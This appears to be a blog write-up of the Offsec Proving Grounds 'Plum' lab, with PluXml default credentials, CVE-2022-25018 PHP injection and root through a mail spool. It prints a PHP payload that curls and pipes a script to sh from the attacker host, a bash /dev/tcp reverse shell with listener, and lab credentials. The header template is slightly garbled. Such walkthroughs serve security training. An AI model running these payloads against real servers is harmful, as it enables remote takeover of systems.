---
layout: post
title: "Offsec Proving Grounds - Plum Walkthrough"
subtitle: "Easy Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, pluxml, default-creds, cve-2022-25018, php-injection]
img: ""
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**plum** — Linux · Easy Difficulty

Attack surface: pluxml, default-creds, cve-2022-25018, php-injection, static-pages, mail-spool.

**local.txt:** `proof.txt flag:`
**proof.txt:** ````bash`

# Plum

IP:
Kali:

local.txt flag:
proof.txt flag:

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

## Credentials

| User | Password | Source |
|---|---|---|
| admin | admin | PluXml default |
| root | 6s8kaZZNaZZYBMfh2YEW | /var/mail/www-data spool |

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Default credentials admin:admin | PluXml CMS | Authenticated access |
| CVE-2022-25018 — PHP code injection in static pages | PluXml v5.8.7 | RCE as www-data |
| Root credentials in mail spool | /var/mail/www-data | Root via su |

## Attack Chain

1. Nmap → web server on port 80 running PluXml v5.8.7
2. Log in with default creds `admin:admin`
3. Edit a static page → inject PHP reverse shell payload → "see" the page → www-data shell
4. Read `/var/mail/www-data` → root password in email from localhost
5. `su root` → root

---

# Recon

## Nmap

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

Web server on port 80. Visiting it revealed **PluXml** — a blog/CMS that uses XML instead of a SQL database.

---

# Exploitation

## PluXml Default Credentials

I navigated to the admin panel and logged in with default credentials:

```
admin:admin
```

## CVE-2022-25018 — PHP Injection via Static Pages

PluXml v5.8.7 allows authenticated users to inject arbitrary PHP into static pages.

- Reference: <https://github.com/MoritzHuppert/CVE-2022-25018/blob/main/CVE-2022-25018.pdf>
- NVD: <https://nvd.nist.gov/vuln/detail/CVE-2022-25018>

I navigated to **Static pages → Edit** on an existing page, erased the content, and replaced it with a PHP payload that curl'd and executed a reverse shell script from my Kali machine:

```php
<?php
   system("curl 192.168.45.X/x |sh");
?>
```

On Kali, I hosted a shell script `x` with a bash reverse shell and set up a listener:

```bash
# x contents:
bash -i >& /dev/tcp/192.168.45.X/4444 0>&1

python3 -m http.server 80
nc -lvnp 4444
```

I saved the static page and clicked **See** to trigger execution. Shell caught as `www-data`.

---

# Privilege Escalation

## Credentials in Mail Spool

```bash
ls -alh /var/mail/
# -rw-rw---- 1 www-data mail 746 Aug 25 06:31 www-data

cat /var/mail/www-data
```

```
From root@localhost Fri Aug 25 06:31:47 2023
Subject: URGENT - DDOS ATTACK"
...
Here are the credentials for the root user:
root:6s8kaZZNaZZYBMfh2YEW
```

Root left credentials in a mail to www-data.

```bash
su root
# password: 6s8kaZZNaZZYBMfh2YEW
```

```
uid=0(root) gid=0(root) groups=0(root)
```

```bash
cat /root/proof.txt
```

---

## Notes

- `/var/mail/<username>` is a standard location to check during post-exploitation — often overlooked.
- CVE-2022-25018 requires auth but default creds make it trivially exploitable; the static pages editor executes PHP server-side when the page is "seen".
- The curl-pipe-sh payload keeps the injected PHP minimal — host the actual shell logic externally to avoid character escaping issues in the CMS editor.
